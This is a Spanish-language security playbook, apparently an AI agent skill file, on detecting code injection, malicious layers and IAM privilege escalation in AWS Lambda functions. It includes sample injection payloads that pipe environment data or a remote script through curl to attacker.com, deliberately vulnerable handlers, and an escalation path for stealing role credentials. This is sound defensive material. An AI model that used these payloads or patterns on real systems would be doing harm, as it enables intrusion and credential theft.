---
name: deteccion-de-inyeccion-en-funciones-serverless
description: 'Detecta y previene ataques de inyección de código dirigidos a funciones
  serverless (AWS Lambda, Azure Functions, Google Cloud Functions) mediante envenenamiento
  de fuentes de eventos, inyección de capas maliciosas, ejecución de comandos en tiempo
  de ejecución y escalada de privilegios IAM mediante la modificación de funciones.
  El analista combina análisis estático del código de la función, correlación de eventos
  de CloudTrail, monitoreo del comportamiento en tiempo de ejecución y auditoría de
  políticas IAM para identificar vectores de inyección en toda la superficie de ataque
  serverless ampliada, incluidos los disparadores de API Gateway, S3, SQS, DynamoDB
  Streams y CloudWatch. Se activa para solicitudes que involucren evaluación de seguridad
  de Lambda, detección de inyección serverless, análisis de envenenamiento de eventos
  de función o investigación de escalada de privilegios serverless.

  '
domain: ciberseguridad
subdomain: seguridad-en-la-nube
tags:
- seguridad-serverless
- inyeccion-lambda
- envenenamiento-de-fuente-de-eventos
- owasp-serverless
- escalada-iam
- cloudtrail
nist_csf:
- PR.IR-01
- ID.AM-08
- GV.SC-06
- DE.CM-01
mitre_attack:
- T1190
- T1059
- T1648
- T1078.004
- T1068
---
# Detección de inyección en funciones serverless

## Cuándo usar

- Al auditar Lambda/Cloud Functions en busca de vulnerabilidades de inyección de código donde datos de eventos no sanitizados fluyen hacia funciones peligrosas en tiempo de ejecución (`eval`, `exec`, `child_process.exec`, `os.system`)
- Al investigar incidentes en los que un atacante modificó código o capas de funciones para establecer persistencia o exfiltrar datos del entorno serverless
- Al detectar rutas de escalada de privilegios donde un adversario con `lambda:UpdateFunctionCode` e `iam:PassRole` puede asumir roles de ejecución con mayores privilegios
- Al analizar ataques de envenenamiento de fuentes de eventos donde cargas útiles maliciosas se inyectan mediante cargas de objetos en S3, mensajes SQS, registros de DynamoDB Stream o solicitudes de API Gateway que disparan la ejecución de funciones
- Al crear reglas de detección para equipos SOC que monitorean cargas de trabajo serverless en busca de modificaciones no autorizadas de funciones, adiciones de capas y patrones de invocación sospechosos

**No usar** para pruebas de carga o simulación de denegación de servicio contra funciones serverless, para pruebas contra funciones en producción que procesan datos reales de clientes sin autorización explícita, ni para modificar políticas IAM en cuentas compartidas sin aprobación de gestión de cambios.

## Prerrequisitos

- Acceso a la cuenta de AWS con permisos de lectura para Lambda, CloudTrail, IAM, CloudWatch Logs y EventBridge
- AWS CLI v2 configurado con credenciales y región apropiadas
- CloudTrail habilitado con Data Events para Lambda (captura eventos `Invoke`) y Management Events (captura `UpdateFunctionCode`, `UpdateFunctionConfiguration`, `CreateFunction`)
- Python 3.9+ con `boto3`, `bandit` (SAST de Python) y `semgrep` para análisis estático
- Acceso al código fuente de la función o paquetes de despliegue para análisis estático
- Acceso a CloudWatch Logs Insights para consultar registros de ejecución de Lambda

## Flujo de trabajo

### Paso 1: Enumerar la superficie de ataque serverless

Mapear todas las funciones Lambda y sus disparadores de fuentes de eventos para comprender los puntos de entrada de inyección:

- **Listar todas las funciones Lambda y sus configuraciones**:
  ```bash
  aws lambda list-functions --query 'Functions[*].[FunctionName,Runtime,Role,Handler,Layers]' --output table
  ```
- **Mapear asignaciones de fuentes de eventos**: Cada asignación de fuente de eventos es un posible punto de entrada de inyección donde datos no confiables ingresan a la función:
  ```bash
  aws lambda list-event-source-mappings --output json | \
    jq '.EventSourceMappings[] | {Function: .FunctionArn, Source: .EventSourceArn, State: .State}'
  ```
- **Identificar disparadores de API Gateway**: Las rutas de API Gateway pasan datos de solicitud HTTP (encabezados, cadenas de consulta, cuerpo, parámetros de ruta) directamente al objeto de evento de Lambda:
  ```bash
  aws apigateway get-rest-apis --query 'items[*].[id,name]' --output table
  ```
  Para cada API, enumerar los recursos y métodos para identificar qué funciones Lambda reciben entradas HTTP controladas por el usuario.
- **Identificar disparadores de eventos S3**: Las notificaciones de buckets de S3 pueden disparar Lambda con claves de objeto y metadatos controlados por el atacante:
  ```bash
  aws s3api get-bucket-notification-configuration --bucket <bucket-name>
  ```
- **Catalogar variables de entorno de funciones**: Los secretos en variables de entorno quedan expuestos si un atacante logra ejecución de código dentro de la función:
  ```bash
  aws lambda get-function-configuration --function-name <name> \
    --query 'Environment.Variables' --output json
  ```
- **Identificar roles de ejecución con privilegios excesivos**: Las funciones con permisos de recurso `*` o políticas administrativas son objetivos de alto valor para escalada:
  ```bash
  aws iam list-attached-role-policies --role-name <lambda-exec-role>
  aws iam list-role-policies --role-name <lambda-exec-role>
  ```

### Paso 2: Análisis estático en busca de sumideros de inyección

Escanear el código de la función en busca de patrones peligrosos que permitan que los datos de eventos inyectados se ejecuten como código o comandos:

- **Descargar paquetes de despliegue de funciones**:
  ```bash
  aws lambda get-function --function-name <name> --query 'Code.Location' --output text | xargs curl -o function.zip
  unzip function.zip -d function_code/
  ```
- **Sumideros de inyección en Python** (entornos de ejecución Python en Lambda): Buscar funciones que ejecuten cadenas como código:
  ```python
  # DANGEROUS: Direct eval/exec of event data
  eval(event['expression'])           # Code injection via eval
  exec(event['code'])                 # Arbitrary code execution
  os.system(event['command'])         # OS command injection
  subprocess.call(event['cmd'], shell=True)  # Shell injection
  os.popen(event['input'])            # Command injection
  pickle.loads(event['data'])         # Deserialization attack
  yaml.load(event['config'])          # YAML deserialization (unsafe loader)
  ```
- **Sumideros de inyección en Node.js** (entornos de ejecución Node.js en Lambda):
  ```javascript
  // DANGEROUS: Direct execution of event data
  eval(event.expression);                    // Code injection
  new Function(event.code)();               // Dynamic function creation
  child_process.exec(event.command);         // OS command injection
  child_process.execSync(event.cmd);         // Synchronous command injection
  vm.runInNewContext(event.script);          // Sandbox escape potential
  require('child_process').exec(event.input); // Import-and-execute pattern
  ```
- **Ejecutar Semgrep con reglas serverless**: Usar reglas diseñadas específicamente para detectar datos de eventos que fluyen hacia sumideros de inyección:
  ```bash
  semgrep --config "p/owasp-top-ten" --config "p/command-injection" \
    --config "p/python-security" function_code/ --json --output semgrep_results.json
  ```
- **Ejecutar Bandit para funciones Python**:
  ```bash
  bandit -r function_code/ -f json -o bandit_results.json \
    -t B102,B301,B307,B602,B603,B604,B605,B606,B607
  ```
  Estos ID de prueba se enfocan específicamente en `exec`, `pickle`, `eval`, `subprocess` con `shell=True` y otros patrones relevantes para inyección.

- **Detección de patrones personalizados**: Buscar patrones de inyección indirecta donde los datos de eventos se concatenan en cadenas que luego se ejecutan:
  ```python
  # Indirect injection: event data flows into SQL query string
  query = f"SELECT * FROM users WHERE id = '{event['userId']}'"
  cursor.execute(query)  # SQL injection

  # Indirect injection: event data flows into template rendering
  template = event['template']
  rendered = jinja2.Template(template).render()  # SSTI
  ```

### Paso 3: Detectar envenenamiento de fuentes de eventos

Analizar las fuentes de eventos en busca de cargas útiles de inyección que exploten cómo Lambda procesa los disparadores:

- **Inyección en clave de evento S3**: Cuando una función Lambda procesa eventos S3, la clave del objeto del registro de evento puede contener cargas útiles de inyección. Un atacante carga un objeto con un nombre de clave malicioso:
  ```python
  # Vulnerable Lambda handler
  def handler(event, context):
      bucket = event['Records'][0]['s3']['bucket']['name']
      key = event['Records'][0]['s3']['object']['key']
      # VULNERABLE: key is attacker-controlled
      os.system(f"aws s3 cp s3://{bucket}/{key} /tmp/file")
  ```
  Ataque: Cargar un objeto con clave `; curl http://attacker.com/exfil?data=$(env)` para inyectar un comando a través del evento S3.

- **Inyección en cuerpo de mensaje SQS**: Lambda procesa mensajes SQS donde el cuerpo contiene datos controlados por el atacante:
  ```python
  # Vulnerable Lambda handler
  def handler(event, context):
      for record in event['Records']:
          message = json.loads(record['body'])
          # VULNERABLE: message content used in eval
          result = eval(message['formula'])
  ```

- **Inyección en encabezado/parámetro de API Gateway**: Los datos de la solicitud HTTP pasan a través de API Gateway hacia el evento Lambda:
  ```python
  # Vulnerable Lambda handler
  def handler(event, context):
      user_agent = event['headers']['User-Agent']
      # VULNERABLE: header value used in shell command
      subprocess.run(f"echo {user_agent} >> /tmp/access.log", shell=True)
  ```

- **Inyección en registro de DynamoDB Stream**: Los elementos modificados de DynamoDB disparan Lambda con los nuevos valores de registro. Si un atacante puede escribir en la tabla, controla los datos del evento:
  ```python
  # Vulnerable Lambda handler
  def handler(event, context):
      for record in event['Records']:
          new_image = record['dynamodb']['NewImage']
          config = new_image['config']['S']
          # VULNERABLE: DynamoDB record value used in exec
          exec(config)
  ```

- **Detección mediante CloudWatch Logs Insights**: Consultar evidencia de intentos de inyección en los registros de ejecución de funciones:
  ```
  fields @timestamp, @message
  | filter @message like /(?i)(eval|exec|os\.system|child_process|subprocess|import os)/
  | filter @message like /(?i)(error|exception|traceback|syntax)/
  | sort @timestamp desc
  | limit 100
  ```

### Paso 4: Detectar inyección de capas Lambda maliciosas

Identificar capas Lambda no autorizadas que intercepten la ejecución de funciones o exfiltren datos:

- **Auditar los adjuntos de capas actuales**: Listar todas las funciones y sus versiones de capa para identificar adiciones inesperadas:
  ```bash
  aws lambda list-functions --query 'Functions[*].[FunctionName,Layers[*].Arn]' --output json
  ```
- **Detectar eventos de modificación de capas en CloudTrail**: Consultar eventos `UpdateFunctionConfiguration` que agreguen o cambien capas:
  ```bash
  aws cloudtrail lookup-events \
    --lookup-attributes AttributeKey=EventName,AttributeValue=UpdateFunctionConfiguration \
    --start-time "2026-03-12T00:00:00Z" \
    --end-time "2026-03-19T23:59:59Z" \
    --query 'Events[*].[EventTime,Username,CloudTrailEvent]'
  ```
  Analizar el JSON `CloudTrailEvent` para verificar si se modificó `Layers` en los parámetros de solicitud.

- **Analizar el contenido de las capas**: Descargar e inspeccionar los paquetes de capa en busca de código malicioso:
  ```bash
  aws lambda get-layer-version --layer-name <layer-name> --version-number <version> \
    --query 'Content.Location' --output text | xargs curl -o layer.zip
  unzip layer.zip -d layer_contents/
  # Search for suspicious patterns
  grep -rn "urllib\|requests\|http\|socket\|exfil\|base64\|subprocess" layer_contents/
  ```

- **Indicadores de secuestro de capas**: Una capa maliciosa puede anular el comportamiento en tiempo de ejecución de la función colocando archivos en la ruta de búsqueda del entorno de ejecución:
  - Python: El código de capa en `/opt/python/` se importa antes que los propios módulos de la función
  - Node.js: El código de capa en `/opt/nodejs/node_modules/` anula las dependencias de la función
  - Una capa que proporcione un paquete `boto3` modificado puede interceptar todas las llamadas a la API de AWS, registrar credenciales y reenviar solicitudes a un punto final controlado por el atacante

- **Consulta de detección de CloudTrail para cambios de capa**:
  ```json
  {
    "source": ["aws.lambda"],
    "detail-type": ["AWS API Call via CloudTrail"],
    "detail": {
      "eventName": ["UpdateFunctionConfiguration20150331v2", "PublishLayerVersion20181031"],
      "errorCode": [{"exists": false}]
    }
  }
  ```

### Paso 5: Detectar escalada de privilegios IAM mediante Lambda

Identificar rutas de escalada donde los atacantes modifican funciones para asumir roles con mayores privilegios:

- **El patrón de escalada de privilegios de Lambda**: Un atacante con permisos `lambda:UpdateFunctionCode` e `iam:PassRole` puede:
  1. Identificar una función Lambda con un rol de ejecución de altos privilegios (p. ej., AdministratorAccess)
  2. Modificar el código de la función para llamar a `sts:GetCallerIdentity` o realizar acciones privilegiadas
  3. Invocar la función, la cual se ejecuta con el rol de altos privilegios
  4. Exfiltrar las credenciales temporales del rol desde las variables de entorno de la función (`AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`)

- **Detectar eventos UpdateFunctionCode**: Monitorear CloudTrail para detectar modificaciones en el código de las funciones:
  ```bash
  aws cloudtrail lookup-events \
    --lookup-attributes AttributeKey=EventName,AttributeValue=UpdateFunctionCode20150331v2 \
    --start-time "2026-03-12T00:00:00Z" \
    --query 'Events[*].[EventTime,Username,Resources[0].ResourceName]' --output table
  ```

- **Detectar PassRole hacia Lambda**: Se requiere `iam:PassRole` para adjuntar un rol de ejecución diferente a una función. Monitorear esto:
  ```
  # CloudWatch Logs Insights on CloudTrail logs
  fields eventTime, userIdentity.arn, requestParameters.functionName, requestParameters.role
  | filter eventName = "UpdateFunctionConfiguration20150331v2"
  | filter ispresent(requestParameters.role)
  | sort eventTime desc
  ```

- **Detectar exfiltración de credenciales desde Lambda**: Una función comprometida puede llamar a STS o crear nuevas entidades IAM:
  ```
  fields eventTime, userIdentity.arn, eventName, sourceIPAddress
  | filter userIdentity.arn like /.*:assumed-role\/.*lambda.*/
  | filter eventName in ["GetCallerIdentity", "CreateUser", "AttachUserPolicy",
      "CreateAccessKey", "AssumeRole", "PutUserPolicy"]
  | sort eventTime desc
  ```

- **Regla de EventBridge para alertas en tiempo real**: Crear una regla de EventBridge para disparar una alerta SNS cada vez que se modifique el código de una función:
  ```json
  {
    "source": ["aws.lambda"],
    "detail-type": ["AWS API Call via CloudTrail"],
    "detail": {
      "eventName": [
        "UpdateFunctionCode20150331v2",
        "UpdateFunctionConfiguration20150331v2",
        "CreateFunction20150331"
      ],
      "errorCode": [{"exists": false}]
    }
  }
  ```

### Paso 6: Implementar prevención de inyección en tiempo de ejecución

Desplegar controles de protección en tiempo de ejecución para prevenir la inyección al momento de la ejecución:

- **Validación de entradas al inicio del manejador**: Validar y sanitizar todos los datos de eventos antes de procesarlos:
  ```python
  import re
  import json
  from functools import wraps

  SAFE_PATTERNS = {
      'userId': re.compile(r'^[a-zA-Z0-9\-]{1,64}$'),
      'email': re.compile(r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'),
      'action': re.compile(r'^(get|list|create|update|delete)$'),
  }

  def validate_event(schema):
      """Decorator that validates Lambda event against a whitelist schema."""
      def decorator(func):
          @wraps(func)
          def wrapper(event, context):
              for field, pattern in schema.items():
                  value = event.get(field, '')
                  if isinstance(value, str) and not pattern.match(value):
                      return {
                          'statusCode': 400,
                          'body': json.dumps({'error': f'Invalid {field}'})
                      }
              return func(event, context)
          return wrapper
      return decorator

  @validate_event(SAFE_PATTERNS)
  def handler(event, context):
      # Event data is validated before reaching this point
      user_id = event['userId']
      # Safe to use in queries with parameterized statements
      return {'statusCode': 200, 'body': json.dumps({'user': user_id})}
  ```

- **Autorización de URL de función Lambda**: Asegurarse de que las funciones expuestas mediante URL requieran autenticación IAM:
  ```bash
  aws lambda get-function-url-config --function-name <name> \
    --query 'AuthType' --output text
  # Must return "AWS_IAM", not "NONE"
  ```

- **Roles de ejecución de mínimo privilegio**: Restringir el rol IAM de la función a los permisos mínimos requeridos:
  ```json
  {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Effect": "Allow",
        "Action": [
          "dynamodb:GetItem",
          "dynamodb:PutItem"
        ],
        "Resource": "arn:aws:dynamodb:us-east-1:111122223333:table/UserTable"
      },
      {
        "Effect": "Allow",
        "Action": "logs:*",
        "Resource": "arn:aws:logs:us-east-1:111122223333:log-group:/aws/lambda/my-function:*"
      }
    ]
  }
  ```

- **SCP para evitar modificaciones peligrosas en Lambda**: Aplicar una política de control de servicios (SCP) a nivel organizacional para restringir quién puede modificar funciones Lambda y pasar roles:
  ```json
  {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Sid": "DenyLambdaCodeUpdateExceptCICD",
        "Effect": "Deny",
        "Action": [
          "lambda:UpdateFunctionCode",
          "lambda:UpdateFunctionConfiguration"
        ],
        "Resource": "*",
        "Condition": {
          "StringNotLike": {
            "aws:PrincipalArn": "arn:aws:iam::*:role/CICD-DeploymentRole"
          }
        }
      }
    ]
  }
  ```

- **AWS Lambda Powertools para registro estructurado**: Emitir eventos de seguridad estructurados que puedan ser ingeridos por el SIEM:
  ```python
  from aws_lambda_powertools import Logger, Tracer
  from aws_lambda_powertools.utilities.validation import validate

  logger = Logger(service="payment-processor")
  tracer = Tracer()

  @logger.inject_lambda_context
  @tracer.capture_lambda_handler
  def handler(event, context):
      logger.info("Processing event", extra={
          "source_ip": event.get('requestContext', {}).get('identity', {}).get('sourceIp'),
          "user_agent": event.get('headers', {}).get('User-Agent'),
          "http_method": event.get('httpMethod'),
      })
  ```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Envenenamiento de fuente de eventos** | Ataque en el que se inyectan datos maliciosos en una fuente de eventos serverless (S3, SQS, DynamoDB Stream, API Gateway) para disparar ejecución de código o inyección cuando la función procesa el evento |
| **Inyección en funciones** | Explotación de datos de eventos no sanitizados que fluyen hacia funciones peligrosas en tiempo de ejecución (eval, exec, os.system, child_process.exec) dentro del manejador de una función serverless |
| **Secuestro de capas Lambda** | Ataque en el que se adjunta una capa Lambda maliciosa a una función para interceptar la ejecución, anular dependencias o exfiltrar datos colocando código en la ruta de búsqueda de módulos del entorno de ejecución |
| **Escalada de privilegios IAM mediante Lambda** | Técnica en la que un atacante con permisos UpdateFunctionCode y PassRole modifica una función para ejecutarse con un rol IAM de mayores privilegios y extrae credenciales temporales |
| **OWASP Serverless Top 10** | Marco de seguridad que identifica los diez riesgos más críticos en arquitecturas serverless, incluidos la inyección (SAS-1), autenticación rota (SAS-2) y funciones con privilegios excesivos (SAS-6) |
| **Inyección en arranque en frío** | Ataque dirigido a la fase de inicialización de la función donde variables de entorno, código de capas y extensiones se ejecutan antes del manejador, potencialmente en un contexto no monitoreado |
| **Rol de ejecución** | El rol IAM asumido por una función Lambda durante su ejecución, que proporciona credenciales temporales que definen los permisos de acceso de la función a las API de AWS |

## Herramientas y sistemas

- **Semgrep**: Herramienta de análisis estático con paquetes de reglas específicos para serverless que detectan datos de eventos fluyendo hacia sumideros de inyección en entornos de ejecución Lambda de Python, Node.js, Java y Go
- **Bandit**: Herramienta SAST específica de Python que identifica problemas de seguridad, incluido el uso de eval, exec, subprocess con shell=True y deserialización con pickle
- **AWS CloudTrail**: Registra eventos de administración de Lambda (UpdateFunctionCode, CreateFunction) y eventos de datos (Invoke) para detectar modificaciones no autorizadas y patrones de invocación anómalos
- **CloudWatch Logs Insights**: Motor de consultas para buscar en los registros de ejecución de Lambda indicadores de intentos de inyección, errores en tiempo de ejecución y patrones de comandos sospechosos
- **AWS Config**: Evalúa las configuraciones de las funciones Lambda frente a reglas de cumplimiento, incluido el inventario de capas, los permisos de rol de ejecución y los tipos de autorización de URL de función
- **Prowler**: Herramienta de código abierto para evaluación de seguridad de AWS con comprobaciones específicas para Lambda sobre acceso público, roles con privilegios excesivos y falta de cifrado

## Escenarios comunes

### Escenario: Detección y respuesta a un ataque de escalada de privilegios basado en Lambda

**Contexto**: Un analista del SOC recibe una alerta de GuardDuty por `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS` en un rol IAM utilizado por múltiples funciones Lambda. La investigación revela que un atacante comprometió las credenciales de AWS de un desarrollador con permisos `lambda:UpdateFunctionCode` y modificó una función de procesamiento de pagos para exfiltrar las credenciales temporales del rol de ejecución.

**Enfoque**:
1. Consultar CloudTrail para eventos `UpdateFunctionCode` en los últimos 7 días con el fin de identificar cuándo se modificó la función y qué entidad principal lo hizo:
   ```
   fields eventTime, userIdentity.arn, requestParameters.functionName, sourceIPAddress
   | filter eventName = "UpdateFunctionCode20150331v2"
   | filter requestParameters.functionName = "payment-processor"
   | sort eventTime desc
   ```
2. Descubrir que la función se modificó desde una dirección IP en una ubicación geográfica inesperada a las 02:47 UTC, fuera de las ventanas normales de despliegue
3. Descargar el código modificado de la función y encontrar un fragmento inyectado que envía por POST `os.environ['AWS_ACCESS_KEY_ID']`, `AWS_SECRET_ACCESS_KEY` y `AWS_SESSION_TOKEN` a un punto final externo en cada invocación
4. Verificar si el atacante también agregó una capa maliciosa consultando eventos `UpdateFunctionConfiguration` con cambios en capas
5. Verificar los permisos del rol de ejecución de la función: el rol payment-processor tiene `dynamodb:*`, `s3:GetObject`, `s3:PutObject` y `sqs:SendMessage` en todos los recursos, superando el mínimo privilegio
6. Buscar en CloudTrail llamadas API realizadas por las credenciales exfiltradas desde fuera de AWS, encontrando `sts:GetCallerIdentity`, `s3:ListBuckets`, `dynamodb:Scan` en la tabla de clientes e intentos de `iam:CreateUser`
7. Responder revirtiendo el código de la función desde el último paquete de despliegue conocido como seguro en el almacén de artefactos de CI/CD, rotando los tokens de sesión del rol de ejecución y agregando una SCP que restrinja `lambda:UpdateFunctionCode` únicamente al rol de CI/CD

**Errores comunes**:
- Revisar solo el código de la función y pasar por alto capas maliciosas que persisten incluso después de revertir el código de la función
- No buscar movimiento lateral desde las credenciales exfiltradas hacia otros servicios de AWS, perdiendo de vista la exfiltración de datos de DynamoDB o S3
- No verificar si el atacante creó nuevos usuarios IAM, claves de acceso o roles durante el periodo en que las credenciales fueron válidas
- Restaurar la función sin preservar primero el código malicioso como evidencia forense
- No implementar controles preventivos (SCP, alertas de EventBridge) después de la remediación, dejando abierta la misma ruta de ataque

## Formato de salida

```
## Serverless Function Injection Assessment

**Account**: 111122223333
**Region**: us-east-1
**Functions Analyzed**: 47
**Event Source Mappings**: 23
**Assessment Date**: 2026-03-19

### Critical Findings

#### FINDING-001: OS Command Injection in S3 Event Handler
**Function**: image-resize-processor
**Runtime**: python3.12
**Severity**: Critical (CVSS 9.8)
**Sink**: os.system() at handler.py:34
**Source**: event['Records'][0]['s3']['object']['key']
**Attack Vector**: Upload S3 object with key containing shell metacharacters
**Proof of Concept**:
  Object key: `; curl http://attacker.com/shell.sh | bash`
  Results in: os.system("convert /tmp/; curl http://attacker.com/shell.sh | bash")
**Remediation**: Replace os.system() with subprocess.run() with shell=False
  and validate the S3 key against an allowlist pattern.

#### FINDING-002: IAM Privilege Escalation Path
**Function**: data-export-worker
**Execution Role**: arn:aws:iam::111122223333:role/DataExportRole
**Role Permissions**: s3:*, dynamodb:*, iam:PassRole, lambda:*
**Risk**: Any user with lambda:UpdateFunctionCode can modify this function
  to execute arbitrary AWS API calls with AdministratorAccess-equivalent permissions.
**Remediation**: Apply least privilege to the execution role, restrict
  lambda:UpdateFunctionCode via SCP to CI/CD pipeline role only.

#### FINDING-003: Unauthorized Layer Attached
**Function**: auth-token-validator
**Layer**: arn:aws:lambda:us-east-1:999888777666:layer:utility-lib:3
**Layer Account**: External account (999888777666)
**Risk**: Layer from untrusted external account can intercept all function
  invocations, modify responses, or exfiltrate environment variables.
**Remediation**: Remove the external layer, vendor the dependency into the
  function's deployment package, add AWS Config rule to block external layers.

### Detection Rules Deployed
- EventBridge rule: Alert on UpdateFunctionCode from non-CI/CD principals
- CloudWatch alarm: Function error rate spike > 3x baseline in 5 minutes
- Config rule: Lambda functions must not have layers from external accounts
- Config rule: Lambda execution roles must not have wildcard resource permissions
```